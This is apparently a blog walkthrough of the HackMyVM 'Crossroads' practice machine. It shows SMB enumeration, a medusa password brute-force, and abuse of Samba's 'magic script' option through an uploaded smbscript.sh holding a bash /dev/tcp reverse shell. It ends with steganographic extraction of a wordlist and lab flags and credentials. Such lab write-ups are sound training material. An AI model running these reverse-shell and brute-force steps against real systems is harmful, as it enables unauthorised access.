---
date: 2025-02-15T21:47:58+08:00
title : 'HackMyVM-Crossroads'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.84 -p 80,139,445 -o nmapscan/nmap_tcp
PORT    STATE SERVICE     VERSION
80/tcp  open  http        Apache httpd 2.4.38 ((Debian))
| http-robots.txt: 1 disallowed entry
|_/crossroads.png
|_http-title: 12 Step Treatment Center | Crossroads Centre Antigua
|_http-server-header: Apache/2.4.38 (Debian)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
MAC Address: 08:00:27:D4:71:51 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: Host: CROSSROADS

Host script results:
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: crossroads
|   NetBIOS computer name: CROSSROADS\x00
|   Domain name: \x00
|   FQDN: crossroads
|_  System time: 2025-02-15T07:47:25-06:00
| smb2-time:
|   date: 2025-02-15T13:47:25
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: CROSSROADS, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
|_clock-skew: mean: 1h59m59s, deviation: 3h27m50s, median: 0s

$ curl http://192.168.1.84/robots.txt
User-agent: *
Disallow: /crossroads.png

$ curl http://192.168.1.84/note.txt
just find three kings of blues
then move to the crossroads
-------------------------------
-abuzerkomurcu

$ exiftool crossroads.png
ExifTool Version Number         : 13.00
File Name                       : crossroads.png
Directory                       : .
File Size                       : 1100 kB
...

$ smbclient --no-pass -L 192.168.1.84

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        smbshare        Disk
        IPC$            IPC       IPC Service (Samba 4.9.5-Debian)
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            CROSSROADS

$ enum4linux 192.168.1.84
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Sat Feb 15 20:20:44 2025

 =========================================( Target Information )=========================================

Target ........... 192.168.1.84
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


 ============================( Enumerating Workgroup/Domain on 192.168.1.84 )============================


[+] Got domain/workgroup name: WORKGROUP


 ================================( Nbtstat Information for 192.168.1.84 )================================

Looking up status of 192.168.1.84
        CROSSROADS      <00> -         B <ACTIVE>  Workstation Service
        CROSSROADS      <03> -         B <ACTIVE>  Messenger Service
        CROSSROADS      <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

...
[+] Enumerating users using SID S-1-5-32 and logon username '', password ''

S-1-5-32-544 BUILTIN\Administrators (Local Group)
S-1-5-32-545 BUILTIN\Users (Local Group)
S-1-5-32-546 BUILTIN\Guests (Local Group)
S-1-5-32-547 BUILTIN\Power Users (Local Group)
S-1-5-32-548 BUILTIN\Account Operators (Local Group)
S-1-5-32-549 BUILTIN\Server Operators (Local Group)
S-1-5-32-550 BUILTIN\Print Operators (Local Group)

[+] Enumerating users using SID S-1-5-21-198007098-3908253677-2746664996 and logon username '', password ''

S-1-5-21-198007098-3908253677-2746664996-501 CROSSROADS\nobody (Local User)
S-1-5-21-198007098-3908253677-2746664996-513 CROSSROADS\None (Domain Group)
S-1-5-21-198007098-3908253677-2746664996-1001 CROSSROADS\albert (Local User)

[+] Enumerating users using SID S-1-22-1 and logon username '', password ''

S-1-22-1-1000 Unix User\albert (Local User)
...


$ medusa -M smbnt -u albert -P /usr/share/wordlists/rockyou.txt -h 192.168.1.84 -t 10
...
2025-02-15 20:32:37 ACCOUNT CHECK: [smbnt] Host: 192.168.1.84 (1 of 1, 0 complete) User: albert (1 of 1, 0 complete) Password: bradley1 (3918 of 14344391 complete)
2025-02-15 20:32:37 ACCOUNT FOUND: [smbnt] Host: 192.168.1.84 User: albert Password: bradley1 [SUCCESS (ADMIN$ - Share Unavailable)
...

albert:bradley1

$ smbclient //192.168.1.84/smbshare -U albert%bradley1
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Mar  2 17:16:13 2021
  ..                                  D        0  Tue Mar  2 18:16:15 2021
  smb.conf                            N     8779  Tue Mar  2 17:14:54 2021

                4000320 blocks of size 1024. 3759668 blocks available
smb: \> get smb.conf
getting file \smb.conf of size 8779 as smb.conf (612.4 KiloBytes/sec) (average 612.4 KiloBytes/sec)

$ cat smb.conf
...
[smbshare]

path = /home/albert/smbshare
valid users = albert
browsable = yes
writable = yes
read only = no
magic script = smbscript.sh
guest ok = no
```

可以看到这里会执行一个 smbscript.sh 的脚本

没有我们就上传一个

```text
$ echo 'bash -c "bash -i >& /dev/tcp/192.168.1.32/1234 0>&1"' > smbscript.sh
smb: \> put smbscript.sh
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.84] 36128
bash: cannot set terminal process group (616): Inappropriate ioctl for device
bash: no job control in this shell
albert@crossroads:/home/albert/smbshare$ id
uid=1000(albert) gid=1000(albert) groups=1000(albert)

albert@crossroads:/home/albert$ cat user.txt
912D12370BBCEA67BF28B03BCB9AA13F

albert@crossroads:/home/albert$ scp crossroads.png dingtom@192.168.1.32:/home/dingtom/crossroads.png.d

$ ll
```

总计 2692

-rw-rw-r--  1 dingtom dingtom 1100255 2021年 3月 2日 crossroads.png

-rw-rw-r--  1 dingtom dingtom 1583196  2月15日 20:49 crossroads.png.d

```text
...

$ zsteg crossroads.png.d
b1,r,lsb,xy         .. text: "j2d6R<Bn`^<z:?3"
b1,r,msb,xy         .. text: "VL&lJ<Bv"
b1,rgb,lsb,xy       .. text: "lakers1\ngirls\nbob123\nbabypink\n12369874\ntiago\nshanna\nmonroe\nleilani\nlarry\nkontol\nhogwarts\nasakapa\nneopets\nmeowmeow\nloveit\nkipper\nilovedan\n313131\ntrunks\nplayboy123\nmyhoney\njustdoit\ngutierrez\nelijah1\nbeaver\nmy2kids\nmendez\nmaximo\nloveforever\nkitten1\njonalyn\ngu"
b2,b,lsb,xy         .. text: "zsCzb{b5k"
b2,rgba,lsb,xy      .. text: "/+;k{ggo"
b3,g,msb,xy         .. text: ")%p~l?\tl_,"
b3,b,lsb,xy         .. text: "y$) Bsomnb"
b3,rgba,lsb,xy      .. text: "?,yO]q'C"
b3,abgr,msb,xy      .. file: MPEG ADTS, layer III, v2,  24 kbps, JntStereo
b4,g,lsb,xy         .. text: "vgfvggfgUC0"
b4,b,lsb,xy         .. text: "#wDUED\"G"
b4,rgb,lsb,xy       .. text: ")hud6Bwh"
b4,bgr,lsb,xy       .. text: "y&xdeF7r"

$ cat wordlist.txt
lakers1
girls
bob123
babypink
12369874
...

$ cat rootcreds
root
___drifting___

root@crossroads:~# cat root.txt
876F96716C3606B09A89F0FA3C1D52EB
```
